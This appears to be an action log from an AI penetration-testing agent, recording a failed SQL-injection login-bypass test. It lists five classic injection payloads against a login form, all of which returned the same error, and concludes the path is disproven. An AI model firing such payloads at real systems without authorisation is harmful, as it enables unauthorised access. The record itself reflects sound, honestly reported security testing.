# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: SQL注入6组全部返回相同错误响应，路径证伪

## Params

```json
{"@action":"output_evidence","evidence":"## SQL注入万能密码测试结论\n\n**判定：证伪**\n\n6组请求（1对照+5注入payload）全部返回相同响应：\n- Status: 200, Size: 3223 bytes\n- Body 均含 `Incorrect username/password!`\n- 无 302 跳转、无 Set-Cookie、无内容差异\n\n测试payload：\n1. `username=invalid_user\u0026password=wrong_pass` (对照) → 200 错误提示\n2. `username=' OR 1=1 --+` → 200 错误提示\n3. `username=' OR 1=1#` → 200 错误提示\n4. `username=' OR '1'='1\u0026password=' OR '1'='1` → 200 错误提示\n5. `username=admin\u0026password=' OR 1=1 --+` → 200 错误提示\n6. `username=admin'--` → 200 错误提示\n\n**结论**：后端未将用户输入拼入SQL查询，或使用了参数化查询/输入过滤，SQL注入认证绕过路径不可行。","human_readable_thought":"SQL注入6组全部返回相同错误响应，路径证伪","identifier":"sqli_all_fail","next_movements":[{"content":"SQL注入万能密码测试已证伪，6组payload全部返回相同错误响应","id":"sqli_verified_fail","op":"add"}]}
```

